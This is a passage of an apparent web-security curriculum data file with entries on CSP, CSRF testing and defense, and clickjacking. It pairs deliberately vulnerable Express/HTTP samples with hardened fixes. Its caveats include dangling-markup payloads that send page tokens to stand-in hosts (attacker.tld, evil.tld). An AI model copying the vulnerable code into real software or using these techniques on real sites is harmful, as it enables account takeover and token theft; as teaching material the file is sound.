      tools: ["DOMPurify", "Chrome DevTools (Trusted Types)", "ESLint eslint-plugin-no-unsanitized", "Semgrep"],
      verificationSteps: [
        "Confirm `</script>` inside hydrated JSON data renders safely as escaped text without closing the script block.",
        "Attempt direct `el.innerHTML = userStr` in DevTools with Trusted Types enabled and confirm `TypeError` rejection.",
        "Submit foreign-namespace `<svg>` and `<math>` markup to the DOMPurify config and verify both tags are stripped.",
        "Run ESLint/Semgrep in CI against a test branch introducing raw `innerHTML` and confirm the build fails.",
      ],
    },
    relatedIds: [6, 8, 5, 19],
  },
  {
    id: 8,
    slug: "08-content-security-policy",
    stageId: 1,
    title: "Content Security Policy (CSP)",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Constraining executable script origins, framing ancestors, base URIs, and network endpoints at the browser layer to limit XSS blast radius and stop clickjacking.",
    mentalModel:
      "Even with careful encoding, complex frontends occasionally ship an XSS or DOM sink bug. Content Security Policy (CSP) acts as a browser-enforced execution sandbox: instead of trusting every script tag or network request inside an origin, the server declares cryptographically random per-response nonces or hashes, turning injected <script> tags and inline handlers into dead text.",
    standards: [
      "W3C Content Security Policy Level 3",
      "OWASP ASVS 5.0 V3.4.3 (Content Security Policy)",
      "OWASP Top 10:2025 A02 (Security Misconfiguration)",
      "CWE-693 (Protection Mechanism Failure)",
    ],
    subtopics: [
      {
        title: "Strict Nonce-Based CSP & 'strict-dynamic'",
        explanation:
          "Allowlist-based CSPs (listing domains like *.googleapis.com) are routinely bypassed via JSONP endpoints or legacy JS libraries; modern Strict CSP binds execution to a single-use cryptographic nonce and propagates trust to dynamically loaded scripts via 'strict-dynamic'.",
        keyMechanism:
          "Generate a 128-bit+ CSPRNG nonce per HTTP response and pair script-src 'nonce-<rand>' 'strict-dynamic' with 'unsafe-inline' ignored by CSP3 browsers.",
      },
      {
        title: "Locking Down Non-Script Injection Vectors",
        explanation:
          "Attackers exploit missing directives like object-src (Flash/PDF plugins) or base-uri (hijacking relative script URLs with <base href=...>) even when script-src is strict.",
        keyMechanism:
          "Always include object-src 'none' and base-uri 'none' (or 'self') alongside script-src.",
      },
      {
        title: "Framing & Form Navigation Controls",
        explanation:
          "CSP replaces legacy X-Frame-Options with frame-ancestors and constrains where HTML forms can submit credentials via form-action.",
        keyMechanism:
          "Set frame-ancestors 'none' (or explicit trusted parent origins) and restrict form-action 'self'.",
      },
      {
        title: "Safe Rollout with Report-Only & Reporting-Endpoints",
        explanation:
          "Deploying an enforcing CSP blindly breaks analytics tags or inline styles; teams first deploy Content-Security-Policy-Report-Only to collect violation telemetry before flipping to enforcement.",
        keyMechanism:
          "Use Reporting-Endpoints and report-to directives to capture blocked URIs and script samples in production.",
      },
    ],
    practicalExample: {
      title: "Upgrading a Bypassable CDN Allowlist CSP to a Per-Request Nonce Strict CSP",
      scenario:
        "A web application uses an allowlist CSP that permits 'unsafe-inline' and a broad CDN domain containing JSONP endpoints.",
      vulnerableOrAttack: {
        language: "http",
        filename: "csp-weak.http",
        code: `HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=3600
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://cdn.example.net

# Weakness 1: 'unsafe-inline' permits injected inline script tags and event handlers.
# Weakness 2: Broad CDN allowlists permit hosted JSONP or legacy JS template gadgets.
# Weakness 3: Missing object-src, base-uri, and frame-ancestors leave plugin, base-tag, and framing gaps.`,
        annotation:
          "Broad domain allowlists, `'unsafe-inline'`, and omitted `base-uri`/`object-src`/`frame-ancestors` directives leave the browser exposed to inline injection and CDN gadget bypasses.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "csp-middleware.ts",
        code: `import crypto from "node:crypto";
import type { NextFunction, Request, Response } from "express";

export function strictCspMiddleware(req: Request, res: Response, next: NextFunction) {
  const nonce = crypto.randomBytes(16).toString("base64");
  res.locals.cspNonce = nonce;

  const policy = [
    "default-src 'none'",
    \`script-src 'nonce-\${nonce}' 'strict-dynamic' https: 'unsafe-inline'\`,
    \`style-src 'self' 'nonce-\${nonce}'\`,
    "img-src 'self' data: https:",
    "connect-src 'self' https://api.example.internal",
    "font-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "frame-ancestors 'none'",
    "form-action 'self'",
    "require-trusted-types-for 'script'",
    "report-to csp-endpoint",
  ].join("; ");

  res.setHeader("Cache-Control", "no-store");
  res.setHeader("Reporting-Endpoints", 'csp-endpoint="https://app.example.internal/api/csp-report"');
  res.setHeader("Content-Security-Policy", policy);
  next();
}`,
        annotation:
          "Issues a fresh 128-bit nonce with `Cache-Control: no-store` (preventing nonce caching), uses an absolute `Reporting-Endpoints` URL per W3C spec, and enforces `'strict-dynamic'`, `object-src 'none'`, `base-uri 'none'`, and Trusted Types.",
      },
      walkthrough: [
        "Audit current CSP headers with Google CSP Evaluator to flag 'unsafe-inline', 'unsafe-eval', wildcards, and JSONP-hosting CDNs.",
        "Eliminate inline event handlers (onclick=) and javascript: URIs, moving inline boot scripts to nonced <script nonce='...'> tags.",
        "Deploy Content-Security-Policy-Report-Only first, inspect violation reports, and ensure CDN/reverse-proxy caching never caches a response containing a nonce.",
        "Promote the policy to enforcing Content-Security-Policy and add require-trusted-types-for 'script' for DOM XSS hardening.",
      ],
    },
    caveats: [
      {
        title: "Caching HTML with a nonce completely breaks Strict CSP",
        detail:
          "If Cloudflare, Varnish, or Next.js ISR caches an HTML document containing a nonce, every user receives the exact same nonce, allowing attackers to read the nonce and execute injected scripts. Nonced HTML must be dynamic (Cache-Control: no-store) or use script hashes.",
      },
      {
        title: "Static single-page apps cannot issue dynamic per-request nonces without edge workers",
        detail:
          "For static S3/GitHub Pages SPAs, use SHA-256/SHA-384 script hashes in CSP or inject per-response nonces via an edge function (Cloudflare Worker / Lambda@Edge).",
      },
      {
        title: "Wildcard img-src or connect-src allows dangling markup exfiltration",
        detail:
          "If HTML injection occurs without script execution, an unclosed <img src='https://attacker.tld/? can capture following page tokens unless img-src is restricted or markup is encoded.",
      },
    ],
    edgeCases: [
      {
        title: "form-action Blocking OAuth / SAML IdP Redirects",
        scenario:
          "Setting form-action 'self' causes Chromium browsers to block a login flow when a server redirects (302) a form submission to an external Identity Provider URL.",
        mitigation:
          "Perform OAuth authorization redirects via standard GET navigation or explicitly include the trusted IdP origin in form-action.",
      },
      {
        title: "Dangling Markup Injection Bypassing script-src",
        scenario:
          "An attacker injects <img src='https://evil.tld/log? into a page containing a hidden CSRF token input, exfiltrating everything up to the next single quote.",
        mitigation:
          "Encode HTML attributes properly, tighten img-src to 'self' or trusted image origins, and avoid placing secrets inside HTML attributes.",
      },
      {
        title: "CSP Bypass via AngularJS / Client Template Gadgets Inside 'self'",
        scenario:
          "When 'unsafe-eval' is absent but an older client-side template engine is bundled in 'self', HTML injection inside a template mount node triggers CSTI without new <script> tags.",
        mitigation:
          "Avoid mixing untrusted HTML into client-framework mount containers and remove legacy template libraries from production bundles.",
      },
    ],
    detection: [
      {
        source: "CSP reporting endpoint telemetry",
        signal:
          "Aggregated `report-to` JSON violations alerting on sudden spikes in blocked `script-src`, `base-uri`, or `frame-ancestors` directives.",
      },
      {
        source: "Synthetic HTTP header monitoring",
        signal:
          "Scheduled header audits flagging missing CSP headers, reintroduction of `'unsafe-eval'`, or identical nonces across consecutive requests.",
      },
      {
        source: "CDN / reverse proxy cache telemetry",
        signal:
          "Alerts when nonced HTML responses return shared cache-hit indicators (`Age > 0` or `X-Cache: HIT`), exposing static nonce reuse.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Evaluate a local Express app's CSP on `localhost` with Google CSP Evaluator, migrate it from an allowlist to a nonce-based Strict CSP in Report-Only mode, and collect violation reports locally.",
      tools: ["Google CSP Evaluator", "Chrome DevTools Security/Console", "Burp Suite", "Reporting API"],
      verificationSteps: [
        "Inject an un-nonced inline `<script>` and `<base>` element into a local test sink and verify browser console blocks both under the enforcing CSP.",
        "Issue two consecutive `curl -I` requests and confirm each returns a distinct random nonce plus `Cache-Control: no-store`.",
        "Inspect local `/api/csp-report` logs to verify violation JSON arrives with `blocked-uri` and `effective-directive` fields.",
        "Confirm Google CSP Evaluator reports zero high-severity findings and verifies `object-src 'none'`, `base-uri 'none'`, and `frame-ancestors 'none'`.",
      ],
    },
    relatedIds: [6, 7, 11, 21],
  },
  {
    id: 9,
    slug: "09-csrf-testing",
    stageId: 1,
    title: "Cross-Site Request Forgery (CSRF) Testing",
    type: "Offensive",
    difficulty: "Foundation",
    summary:
      "Testing whether an attacker-controlled website can coerce an authenticated victim browser into issuing unintended state-changing requests using ambient session credentials.",
    mentalModel:
      "Browsers automatically attach ambient credentials (session cookies, HTTP Basic auth, client certificates) to cross-site HTTP requests triggered by forms, images, or redirects. If a server relies solely on ambient cookies to authorize a state change without verifying request intent (CSRF token, custom header, or SameSite isolation), any page the victim visits can forge actions on their behalf.",
    standards: [
      "OWASP Top 10:2025 A01 (Broken Access Control)",
      "OWASP ASVS 5.0 V3.5 (CSRF)",
      "CWE-352 (Cross-Site Request Forgery)",
      "MITRE ATT&CK T1185 (Browser Session Hijacking)",
    ],
    subtopics: [
      {
        title: "GET & Simple Form-POST CSRF",
        explanation:
          "State-changing GET routes are exploitable via a simple <img> or link navigation, while standard POST forms auto-submit silently inside a hidden iframe or popup without user clicks.",
        keyMechanism:
          "Auto-submit an HTML <form method='POST'> targeting the victim endpoint from an attacker page.",
      },
      {
        title: "JSON Content-Type Downgrade (text/plain Smuggling)",
        explanation:
          "Fetch requests with Content-Type: application/json trigger a CORS preflight OPTIONS check, which blocks cross-site CSRF. However, if the backend parses JSON bodies regardless of Content-Type, an HTML form using enctype='text/plain' bypasses preflight completely.",
        keyMechanism:
          "Because `text/plain` is a CORS-safelisted media type, a cross-site HTML form submits without an OPTIONS preflight when the server parses raw bodies as JSON.",
      },
      {
        title: "Token & Origin Check Bypass Testing",
        explanation:
          "Testing goes beyond missing tokens: check whether tokens are tied to the session, accepted when empty or omitted, bypassed by switching POST to GET/PUT, or left unvalidated when Referer is stripped via meta referrer policy.",
        keyMechanism:
          "Replay another user's CSRF token, remove the token parameter entirely, or suppress Referer using <meta name='referrer' content='no-referrer'>.",
      },
      {
        title: "Login & OAuth Account-Linking CSRF",
        explanation:
          "Missing CSRF protection on login or OAuth callback endpoints lets attackers force a victim's browser into the attacker's account (to harvest saved searches/payment cards) or link the attacker's social login to the victim's account.",
        keyMechanism:
          "Omit or replay the OAuth state parameter on /auth/callback to bind an attacker's identity to the victim session.",
      },
    ],
    practicalExample: {
      title: "Exploiting a JSON Endpoint via Content-Type Downgrade (text/plain Form CSRF)",
      scenario:
        "An account-email update endpoint expects JSON and relies only on session cookies without an anti-CSRF token or strict Content-Type enforcement.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "account-email.vulnerable.ts",
        code: `import type { Request, Response } from "express";

export async function updateEmail(req: Request, res: Response) {
  // Vulnerable 1: Parses raw text/plain bodies as JSON without checking Content-Type
  const rawBody = typeof req.body === "string" ? req.body : JSON.stringify(req.body);
  const payload = JSON.parse(rawBody);
  // Vulnerable 2: Relies solely on ambient session cookies; no Fetch Metadata or CSRF token check
  // A cross-site HTML form using enctype="text/plain" bypasses CORS preflight completely
  await updateUserEmail(req.session.userId, payload.email);
  return res.json({ status: "updated" });
}`,
        annotation:
          "Parsing `text/plain` bodies as JSON without checking `Content-Type`, `Sec-Fetch-Site`, or a session-bound anti-CSRF token lets simple cross-site forms bypass CORS preflight.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "account-email.safe.ts",
        code: `import type { Request, Response } from "express";
import { verifyCsrfToken } from "./csrf";

export async function updateEmail(req: Request, res: Response) {
  // 1. Enforce exact JSON media type (forces CORS preflight cross-origin)
  if (!req.is("application/json")) {
    return res.status(415).json({ error: "Unsupported Media Type" });
  }
  // 2. Reject cross-site browser requests via Fetch Metadata
  if (req.get("sec-fetch-site") === "cross-site") {
    return res.status(403).json({ error: "Cross-site request blocked" });
  }
  // 3. Validate session-bound anti-CSRF token
  if (!verifyCsrfToken(req.session.id, req.get("x-csrf-token"))) {
    return res.status(403).json({ error: "Invalid CSRF token" });
  }
  // Proceed with authenticated email update...
  return res.json({ status: "updated" });
}`,
        annotation:
          "Enforcing strict Content-Type, checking Sec-Fetch-Site, and verifying a session-bound CSRF token defeats both simple forms and text/plain downgrades.",
      },
      walkthrough: [
        "Inspect all state-changing endpoints and session cookies (checking HttpOnly, Secure, SameSite attributes).",
        "Test removing the CSRF token, substituting a token from a second test account, or flipping HTTP method from POST to GET.",
        "For JSON endpoints, attempt sending text/plain form payloads and fetch(..., { mode: 'no-cors' }) requests.",
        "Test OAuth/SSO callbacks by dropping or replaying the state parameter to verify account-linking CSRF resistance.",
      ],
    },
    caveats: [
      {
        title: "Bearer tokens in Authorization headers are naturally immune to CSRF unless auto-attached",
        detail:
          "If an SPA stores JWTs in memory and explicitly sends Authorization: Bearer <token>, third-party sites cannot attach that header automatically. However, storing the JWT in a cookie reintroduces CSRF.",
      },
      {
        title: "SameSite=Lax does not stop state-changing GET requests",
        detail:
          "Top-level navigations (window.open or <a> clicks) carry SameSite=Lax cookies; any state change triggered on GET remains fully exploitable.",
      },
      {
        title: "Referer-only checks fail behind privacy proxies and no-referrer policies",
        detail:
          "Many servers accept requests when the Referer header is absent so privacy-focused browsers do not break, allowing attackers to strip Referer via <meta name='referrer' content='no-referrer'>.",
      },
    ],
    edgeCases: [
      {
        title: "Chromium 2-Minute SameSite=Lax+POST Grace Window",
        scenario:
          "When a session cookie omits an explicit SameSite attribute, Chromium defaults it to Lax but allows cross-site POST submissions for the first 120 seconds after cookie issuance (Lax+POST) to avoid breaking SSO.",
        mitigation:
          "Always declare SameSite=Lax or SameSite=Strict explicitly on session cookies and never rely on browser defaults alone.",
      },
      {
        title: "Cross-Subdomain Cookie Poisoning Against Double-Submit CSRF",
        scenario:
          "A compromised or legacy sibling subdomain (blog.example.com) sets a cookie with Domain=.example.com, overwriting the victim's CSRF cookie with a known value for the main app.",
        mitigation:
          "Bind CSRF tokens cryptographically to the user's server session (HMAC) and prefix cookies with __Host- so subdomains cannot overwrite them.",
      },
      {
        title: "Method-Override Header or Query Parameter Abuse",
        scenario:
          "A framework middleware supports ?_method=DELETE on POST requests, bypassing CSRF middleware that only inspected specific HTTP methods.",
        mitigation:
          "Disable HTTP method-override middleware unless strictly required, and apply CSRF validation uniformly across all non-idempotent handlers.",
      },
    ],
    detection: [
      {
        source: "Reverse proxy / WAF access logs",
        signal:
          "State-changing requests (`POST`, `PUT`, `DELETE`) arriving with `Sec-Fetch-Site: cross-site` or unexpected `Origin` headers on cookie-authenticated routes.",
      },
      {
        source: "Application security logs",
        signal:
          "Elevated HTTP 403/415 rejections caused by missing/invalid CSRF tokens or disallowed `text/plain` content types on JSON endpoints.",
      },
      {
        source: "Identity / OAuth audit logs",
        signal:
          "Auth callback failures triggered by missing, replayed, or mismatched `state` parameters indicating potential login or account-linking CSRF probing.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a two-origin local test harness (`localhost:3000` vs. `127.0.0.1:9999`) alongside PortSwigger CSRF labs to verify token binding, Content-Type enforcement, and SameSite behavior.",
      tools: ["Burp Suite (CSRF PoC Generator)", "Chrome DevTools", "OWASP ZAP"],
      verificationSteps: [
        "Confirm a cross-origin `text/plain` request from `127.0.0.1:9999` fails with HTTP 403/415 when `Content-Type`, `Sec-Fetch-Site`, and CSRF token checks are active.",
        "Swap CSRF tokens between two distinct authenticated test sessions and verify strict HTTP 403 rejection.",
        "Verify `Set-Cookie` headers explicitly declare `SameSite=Lax` or `Strict` so browser `Lax+POST` fallback windows never apply.",
        "Confirm OAuth/SAML callback handlers reject omitted or replayed `state` nonces.",
      ],
    },
    relatedIds: [10, 11, 12, 29],
  },
  {
    id: 10,
    slug: "10-anti-csrf-samesite-hardening",
    stageId: 1,
    title: "Anti-CSRF Tokens & SameSite Cookie Hardening",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Preventing forged cross-site state changes by binding unpredictable session-scoped anti-CSRF tokens, validating Fetch Metadata headers, and hardening cookie flags.",
    mentalModel:
      "Anti-CSRF defense proves request intent: a third-party website can make the victim's browser send cookies automatically, but Same-Origin Policy prevents it from reading an unpredictable token from the legitimate site or forging custom headers/Fetch Metadata. Layering session-bound tokens, __Host- cookies, and Sec-Fetch-Site checks creates resilient protection even if one layer is misconfigured.",
    standards: [
      "OWASP ASVS 5.0 V3.5 (CSRF Defense)",
      "OWASP Top 10:2025 A01 (Broken Access Control)",
      "RFC 6265bis (Cookie Prefixes & SameSite)",
      "W3C Fetch Metadata Request Headers",
    ],
    subtopics: [
      {
        title: "Synchronizer & HMAC-Bound Double-Submit Tokens",
        explanation:
          "For stateful sessions, store or derive a CSPRNG token bound to the server session ID via HMAC-SHA256 and require it in a custom header or hidden form field verified in constant time.",
        keyMechanism:
          "Compute HMAC(serverKey, sessionId + '!' + randomNonce) so stateless double-submit tokens cannot be forged by cookie-tossing attackers.",
      },
      {
        title: "Cookie Security Attributes & __Host- Prefix",
        explanation:
          "Set HttpOnly (blocks JS reads), Secure (HTTPS-only), SameSite=Lax or Strict (restricts cross-site transmission), and the __Host- name prefix (locks cookie to exact host with Path=/ and no Domain attribute).",
        keyMechanism:
          "Use Set-Cookie: __Host-sid=...; HttpOnly; Secure; SameSite=Lax; Path=/ to defeat subdomain cookie injection.",
      },
      {
        title: "Fetch Metadata (Sec-Fetch-Site) Defense",
        explanation:
          "Modern browsers send unforgeable Sec-Fetch-Site headers (same-origin, same-site, cross-site, none). Rejecting cross-site state-changing requests blocks CSRF cleanly before business logic runs.",
        keyMechanism:
          "Deny POST/PUT/PATCH/DELETE requests when Sec-Fetch-Site === 'cross-site' unless the endpoint is an explicitly public webhook or CORS API.",
      },
      {
        title: "Custom Headers & Strict Media Types",
        explanation:
          "Requiring application/json or a custom header (e.g., X-Requested-With / X-CSRF-Token) forces browsers into a CORS preflight OPTIONS check that fails unless CORS explicitly allows the origin.",
        keyMechanism:
          "Reject non-JSON Content-Types on JSON APIs with HTTP 415 so simple HTML forms cannot invoke the handler.",
      },
    ],
    practicalExample: {
      title: "Implementing __Host- Session Cookies, HMAC CSRF Tokens, and Fetch Metadata Checks",
      scenario:
        "Hardening a session-authenticated Express backend against cross-site form submissions and subdomain cookie tossing.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "session-setup.vulnerable.ts",
        code: `import type { Response } from "express";

export function issueSessionCookie(res: Response, sid: string) {
  // Vulnerable: missing Secure, HttpOnly, SameSite, and __Host- prefix
  res.cookie("sid", sid, {
    domain: ".example.com", // Shared across all subdomains, including untrusted ones
    path: "/",
  });
}`,
        annotation:
          "Cookies scoped to .example.com without HttpOnly, Secure, or SameSite can be read via XSS, intercepted over HTTP, and forged across subdomains.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "csrf-hardening.safe.ts",
        code: `import crypto from "node:crypto";
import type { NextFunction, Request, Response } from "express";

const CSRF_SECRET = process.env.CSRF_HMAC_KEY!; // 32-byte key from KMS/Vault

export function issueHardenedCookie(res: Response, sid: string) {
  res.cookie("__Host-sid", sid, {
    httpOnly: true,
    secure: true,
    sameSite: "lax",
    path: "/",
  });
}

export function createCsrfToken(sessionId: string): string {
  const nonce = crypto.randomBytes(16).toString("hex");
  const sig = crypto.createHmac("sha256", CSRF_SECRET).update(\`\${sessionId}:\${nonce}\`).digest("hex");
  return \`\${nonce}.\${sig}\`;
}

export function csrfGuard(req: Request, res: Response, next: NextFunction) {
  if (["GET", "HEAD", "OPTIONS"].includes(req.method)) return next();

  if (req.get("sec-fetch-site") === "cross-site") {
    return res.status(403).json({ error: "Cross-site state change denied" });
  }

  const headerToken = req.get("x-csrf-token") ?? "";
  const [nonce, sig] = headerToken.split(".");
  if (!nonce || !sig || !req.session?.id) {
    return res.status(403).json({ error: "Missing CSRF token" });
  }

  const expected = crypto.createHmac("sha256", CSRF_SECRET).update(\`\${req.session.id}:\${nonce}\`).digest("hex");
  const sigBuf = Buffer.from(sig, "utf8");
  const expectedBuf = Buffer.from(expected, "utf8");
  const valid = sigBuf.length === expectedBuf.length && crypto.timingSafeEqual(sigBuf, expectedBuf);

  return valid ? next() : res.status(403).json({ error: "Invalid CSRF token" });
}`,
        annotation:
          "Combines __Host- strict host-locked cookies, Fetch Metadata blocking, and constant-time HMAC verification bound to the server session ID.",
      },
      walkthrough: [
        "Switch session cookies to the __Host- prefix with HttpOnly, Secure, Path=/, and explicit SameSite=Lax (or Strict for high-sensitivity actions).",
        "Add Fetch Metadata middleware that rejects cross-site mutations early while exempting explicitly public callbacks.",
        "Bind CSRF tokens to the active session ID via HMAC-SHA256 and compare signatures using timingSafeEqual.",
        "Ensure GET/HEAD/OPTIONS routes remain strictly idempotent with zero side effects.",
      ],
    },
    caveats: [
      {
        title: "SameSite=Strict breaks external login links and SSO redirects",
        detail:
          "Clicking a notification link in email or returning from an external SSO IdP will arrive without a SameSite=Strict cookie, making users appear logged out. Use SameSite=Lax for the primary session cookie and reserve Strict or step-up re-auth for high-risk actions.",
      },
      {
        title: "Per-request rotating CSRF tokens break multi-tab workflows",
        detail:
          "Invalidating the CSRF token on every request causes legitimate users with two open browser tabs to fail validation in the first tab; scope tokens to the session lifetime instead.",
      },
      {
        title: "__Host- cookies require HTTPS even in staging",
        detail:
          "Browsers silently drop Set-Cookie headers starting with __Host- over plain HTTP (except localhost in modern browsers) or if Domain= is included.",
      },
    ],
    edgeCases: [
      {
        title: "SAML / OIDC Cross-Site POST Callbacks",
        scenario:
          "An external Identity Provider posts an authentication assertion via response_mode=form_post, which arrives with Sec-Fetch-Site: cross-site and without a SameSite=Lax cookie.",
        mitigation:
          "Exempt the specific SSO callback endpoint from Sec-Fetch-Site blocking and rely on the signed/encrypted IdP assertion plus an encrypted state/nonce cookie or server-side transaction ID.",
      },
      {
        title: "Non-Browser Clients and Mobile Apps",
        scenario:
          "Native mobile apps or CLI clients do not send Sec-Fetch-Site headers.",
        mitigation:
          "Treat missing Sec-Fetch-Site headers safely when Authorization: Bearer tokens are used, while still enforcing CSRF tokens whenever cookie authentication is used.",
      },
      {
        title: "Same-Site Sibling Subdomain Compromise",
        scenario:
          "An attacker controls legacy.example.com. Because legacy.example.com is same-site (not cross-site) to app.example.com, SameSite cookies and Sec-Fetch-Site: same-site still pass!",
        mitigation:
          "Rely on HMAC session-bound CSRF tokens (which legacy.example.com cannot read across origins) and separate untrusted apps onto distinct eTLD+1 domains (via the Public Suffix List).",
      },
    ],
    detection: [
      {
        source: "Application middleware logs",
        signal:
          "Spikes in HTTP 403 CSRF guard denials broken down by route, `Sec-Fetch-Site` value, and session ID indicating forged-request attempts or client regressions.",
      },
      {
        source: "Synthetic response header checks",
        signal:
          "Post-deploy monitors alerting if session `Set-Cookie` headers lose the `__Host-` prefix, `HttpOnly`, `Secure`, or explicit `SameSite` attribute.",
      },
      {
        source: "Reverse proxy / WAF telemetry",
        signal:
          "Requests sending HTTP method-override headers (`X-HTTP-Method-Override`, `?_method=`) or unexpected cross-site `Origin` headers to state-changing routes.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Implement `__Host-` cookies, `Sec-Fetch-Site` enforcement, and HMAC-bound CSRF tokens on a local Express or FastAPI app (`localhost`), and verify with cross-origin Playwright tests.",
      tools: ["Playwright", "Burp Suite", "Chrome DevTools Application Tab", "curl"],
      verificationSteps: [
        "Inspect `Set-Cookie` in DevTools to confirm `__Host-` prefix, `HttpOnly`, `Secure`, `SameSite=Lax`, and absence of `Domain`.",
        "Submit a cross-site form from `http://127.0.0.1:9999` to `https://localhost:3000` and verify HTTP 403 rejection.",
        "Send a malformed multi-byte UTF-8 `X-CSRF-Token` header of equal character length and confirm clean HTTP 403 (no 500 `RangeError`).",
        "Confirm opening two tabs simultaneously allows both to submit state changes cleanly with session-bound HMAC tokens.",
      ],
    },
    relatedIds: [9, 8, 28, 29],
  },
  {
    id: 11,
    slug: "11-clickjacking-frame-busting",
    stageId: 1,
    title: "Clickjacking (UI Redressing) & Frame Busting",
    type: "Both",
    difficulty: "Foundation",
    summary:
      "Testing whether an attacker can embed sensitive pages inside transparent or cropped iframes to hijack user clicks, and defending with CSP frame-ancestors.",
    mentalModel:
      "Clickjacking exploits visual trust: a user believes they are clicking a harmless button on an attacker's page, while a transparent <iframe> overlaid above or aligned beneath the cursor actually delivers that click to an authenticated control (such as deleting an account, granting OAuth permissions, or transferring funds) on the target origin.",
    standards: [
      "OWASP Top 10:2025 A02 (Security Misconfiguration)",
      "OWASP ASVS 5.0 V3.4.6",
      "CWE-1021 (Improper Restriction of Rendered UI Layers or Frames)",
      "W3C CSP Level 3 (frame-ancestors)",
    ],
    subtopics: [
      {
        title: "Transparent Iframe & Multi-Step Clickjacking",
        explanation:
          "Attackers load a target endpoint inside an <iframe style='opacity:0.001'> positioned directly over decoy UI buttons, tricking users into executing single-click or sequenced multi-click actions.",
        keyMechanism:
          "Align z-index and CSS pointer-events so visual decoys sit beneath an invisible interactive frame.",
      },
      {
        title: "Why JavaScript Frame-Busting Fails",
        explanation:
          "Legacy scripts like if (top !== self) top.location = self.location can be neutralized by loading the target inside <iframe sandbox='allow-forms allow-scripts'> (omitting allow-top-navigation) or cancelling navigation via onbeforeunload.",
        keyMechanism:
          "HTML5 iframe sandbox attributes selectively strip top-level navigation privileges from framed scripts.",
      },
      {
        title: "CSP frame-ancestors & X-Frame-Options",
        explanation:
          "Browser-enforced HTTP response headers stop framing before rendering. CSP frame-ancestors supersedes X-Frame-Options and supports multiple explicit parent origins.",
        keyMechanism:
          "Serve Content-Security-Policy: frame-ancestors 'none' (or explicit origins) alongside X-Frame-Options: DENY for legacy clients.",
      },
      {
        title: "IntersectionObserver v2 & High-Risk Step-Up Friction",
        explanation:
          "For widgets that legitimately must be embedded cross-origin (such as payment buttons or OAuth prompts), browsers support IntersectionObserver v2 trackVisibility and require re-authentication or drag/confirmation dialogs.",
        keyMechanism:
          "Use trackVisibility: true to detect occlusion or transparency manipulation before activating sensitive embedded buttons.",
      },
    ],
    practicalExample: {
      title: "Bypassing Legacy JS Frame-Busting vs. Enforcing CSP frame-ancestors",
      scenario:
        "An account-deletion settings page relies on client-side JavaScript frame-busting instead of HTTP framing headers.",
      vulnerableOrAttack: {
        language: "http",
        filename: "delete-account.vulnerable.http",
        code: `HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
# Missing Content-Security-Policy: frame-ancestors and X-Frame-Options headers

<!doctype html>
<html>
  <head>
    <script>
      // Legacy JS frame-buster: neutralized by <iframe sandbox="allow-forms allow-scripts allow-same-origin">
      if (window.top !== window.self) { window.top.location = window.self.location; }
    </script>
  </head>
  <body><form method="POST" action="/settings/delete-account"><button>Delete Account</button></form></body>
</html>`,
        annotation:
          "Without HTTP framing headers, relying on `window.top.location` fails whenever an embedding page uses the HTML5 `sandbox` attribute without `allow-top-navigation`.",
      },
      hardenedOrDefense: {
        language: "http",
        filename: "anti-clickjacking.http",
        code: `HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Security-Policy: default-src 'self'; frame-ancestors 'none'
X-Frame-Options: DENY

# For pages that MUST be embedded by a partner origin:
# Content-Security-Policy: frame-ancestors 'self' https://partner.example.com`,
        annotation:
          "CSP frame-ancestors 'none' instructs the browser to refuse rendering the document inside any frame or object element regardless of sandbox attributes.",
      },
      walkthrough: [
        "Check every HTML and sensitive OAuth/payment response for Content-Security-Policy frame-ancestors and X-Frame-Options headers.",
        "Build a local HTML harness embedding the target inside both a regular <iframe> and a <iframe sandbox='allow-forms allow-scripts'>.",
        "Verify whether cookies are sent inside the cross-origin frame (SameSite=None vs. SameSite=Lax) and whether unauthenticated click flows remain abusable.",
        "Remediate by returning frame-ancestors 'none' globally via reverse proxy or web framework middleware, allowing exceptions only per route.",
      ],
    },
    caveats: [
      {
        title: "X-Frame-Options: ALLOW-FROM is deprecated and ignored",
        detail:
          "Modern Chromium, Firefox, and Safari ignore X-Frame-Options: ALLOW-FROM entirely. Whenever multi-origin embedding is required, use CSP frame-ancestors.",
      },
      {
        title: "Setting framing headers only on login pages misses post-login actions",
        detail:
          "Attackers target authenticated settings, API key generation, and OAuth consent screens; framing protection must cover every HTML route.",
      },
      {
        title: "SameSite=Lax only hides authenticated state in frames, not public workflows",
        detail:
          "While SameSite=Lax prevents session cookies from traveling inside cross-origin iframes, unauthenticated state changes (e.g., newsletter abuse, OAuth start, or cookie-less flows) or SameSite=None SSO apps remain vulnerable.",
      },
    ],
    edgeCases: [
      {
        title: "Window-Positioning Clickjacking Without Iframes (Popup Redressing)",
        scenario:
          "When frame-ancestors 'none' blocks iframes, an attacker opens an OAuth consent window via window.open() positioned beneath a timed game click, switching focus milliseconds before the user clicks.",
        mitigation:
          "Add short interaction cooldowns (e.g., 500ms disabled state on newly focused OAuth Allow buttons) and require explicit consent confirmation.",
      },
      {
        title: "Drag-and-Drop Data Exfiltration",
        scenario:
          "An attacker frames a page containing secrets or form inputs and tricks the user into dragging a decoy slider that actually selects and drops text across frames.",
        mitigation:
          "Enforce frame-ancestors 'none' on all pages displaying user secrets or tokens.",
      },
      {
        title: "Reverse Proxy Overwriting App CSP Headers",
        scenario:
          "The application sets frame-ancestors 'none', but an ingress NGINX/CDN rule adds a second generic Content-Security-Policy header or strips it on error pages (404/500).",
        mitigation:
          "Inject framing headers centrally at the edge gateway/ingress for all status codes (including 4xx/5xx) and audit live headers via curl.",
      },
    ],
    detection: [
      {
        source: "CSP violation reports",
        signal:
          "Browser reports recording `frame-ancestors` violations that reveal external origins attempting to embed protected application routes.",
      },
      {
        source: "DAST / HTTP header compliance scans",
        signal:
